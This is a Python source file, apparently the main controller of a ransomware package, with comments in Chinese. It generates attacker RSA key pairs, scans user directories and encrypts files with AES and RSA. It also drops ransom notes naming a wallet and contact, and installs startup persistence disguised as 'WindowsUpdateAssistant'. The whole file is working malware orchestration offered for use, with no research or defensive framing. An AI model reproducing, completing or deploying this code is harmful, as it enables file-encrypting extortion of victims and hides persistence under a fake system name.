"""master.py - 勒索软件主控

统一编排：生成/加载 RSA 密钥 -> 遍历用户目录 -> AES+RSA 加密 -> 投递勒索信 -> 开机自启。
"""
from __future__ import annotations

import os
import uuid
import argparse
from typing import Optional

from . import crypto_engine, encryptor, decryptor, ransomnote, persistence, scanner


def generate_attacker_keys(out_dir: str = ".") -> tuple:
    """生成攻击者密钥对：私钥自留，公钥随样本分发。返回 (pub_path, priv_path)。"""
    os.makedirs(out_dir, exist_ok=True)
    pub, priv = crypto_engine.generate_rsa_keypair()
    pub_path = os.path.join(out_dir, "attacker_public.pem")
    priv_path = os.path.join(out_dir, "attacker_private.pem")
    with open(pub_path, "wb") as f:
        f.write(pub)
    with open(priv_path, "wb") as f:
        f.write(priv)
    return pub_path, priv_path


def load_or_generate_pub(pub_path: Optional[str]) -> bytes:
    """加载公钥；不存在则自动生成一对并返回公钥。"""
    if pub_path and os.path.isfile(pub_path):
        with open(pub_path, "rb") as f:
            return f.read()
    p, _ = generate_attacker_keys(os.path.dirname(pub_path) if pub_path else ".")
    with open(p, "rb") as f:
        return f.read()


def encrypt_campaign(
    public_pem: bytes,
    roots: Optional[list] = None,
    threads: int = 8,
    wallet: str = ransomnote.DEFAULT_WALLET,
    contact: str = ransomnote.DEFAULT_CONTACT,
    note_id: Optional[str] = None,
    install_persist: bool = True,
    verbose: bool = True,
) -> dict:
    """完整加密战役：扫描 -> 加密 -> 勒索信 -> 自启。返回汇总 dict。"""
    if note_id is None:
        note_id = uuid.uuid4().hex[:16].upper()

    if verbose:
        print(f"[*] 目标 ID: {note_id}")
        print("[*] 开始扫描用户目录...")

    files = scanner.scan(roots)
    if verbose:
        print(f"[*] 发现 {len(files)} 个待加密文件")

    enc = encryptor.Encryptor(public_pem, threads)
    stats = enc.encrypt_many(files, on_progress=(
        (lambda d, t: print(f"\r[*] 加密进度 {d}/{t}", end="", flush=True))
        if verbose else None
    ))
    if verbose:
        print()

    # 投递勒索信
    target_roots = roots if roots is not None else scanner._iter_user_dirs()
    notes = ransomnote.drop_notes_everywhere(target_roots, wallet, contact, note_id)
    if verbose:
        print(f"[*] 已投递 {len(notes)} 封勒索信")

    # 开机自启
    persist_result = persistence.install_persistence() if install_persist else {}
    if verbose:
        print(f"[*] 持久化结果: {persist_result}")

    return {
        "note_id": note_id,
        "stats": stats,
        "notes_dropped": len(notes),
        "persistence": persist_result,
    }


def main(argv=None) -> int:
    parser = argparse.ArgumentParser(prog="cryptolocker", description="勒索软件主控")
    sub = parser.add_subparsers(dest="cmd")

    # 攻击者侧：生成密钥
    p_gen = sub.add_parser("genkeys", help="生成 RSA 密钥对（私钥自留，公钥分发）")
    p_gen.add_argument("-o", "--out", default=".", help="输出目录")

    # 加密
    p_enc = sub.add_parser("encrypt", help="执行加密战役")
    p_enc.add_argument("--pub", help="RSA 公钥路径（缺省自动生成）")
    p_enc.add_argument("--threads", type=int, default=8)
    p_enc.add_argument("--wallet", default=ransomnote.DEFAULT_WALLET)
    p_enc.add_argument("--contact", default=ransomnote.DEFAULT_CONTACT)
    p_enc.add_argument("--no-persist", action="store_true", help="跳过开机自启")
    p_enc.add_argument("--root", action="append", help="指定扫描根目录（可多次）")

    # 攻击者侧：解密恢复
    p_dec = sub.add_parser("decrypt", help="用私钥批量解密")
    p_dec.add_argument("--priv", required=True, help="RSA 私钥路径")
    p_dec.add_argument("--root", action="append", help="指定扫描根目录")

    # 清除自启
    p_rm = sub.add_parser("remove-persist", help="清除开机自启")
    p_rm.add_argument("--name", default="WindowsUpdateAssistant")

    args = parser.parse_args(argv)

    if args.cmd == "genkeys":
        pub, priv = generate_attacker_keys(args.out)
        print(f"[+] 公钥: {pub}")
        print(f"[+] 私钥: {priv}  <-- 妥善保管")
        return 0

    if args.cmd == "encrypt":
        pub = load_or_generate_pub(args.pub)
        result = encrypt_campaign(
            pub,
            roots=args.root,
            threads=args.threads,
            wallet=args.wallet,
            contact=args.contact,
            install_persist=not args.no_persist,
        )
        print("[+] 加密完成:")
        print(f"    ID: {result['note_id']}")
        print(f"    加密文件数: {result['stats']['encrypted']}")
        print(f"    失败数: {result['stats']['failed']}")
        print(f"    勒索信: {result['notes_dropped']}")
        return 0

    if args.cmd == "decrypt":
        with open(args.priv, "rb") as f:
            priv = f.read()
        res = decryptor.run_full_decrypt(priv, args.root)
        print(f"[+] 解密完成: {res}")
        return 0

    if args.cmd == "remove-persist":
        res = persistence.remove_persistence(args.name)
        print(f"[+] 清除结果: {res}")
        return 0

    parser.print_help()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
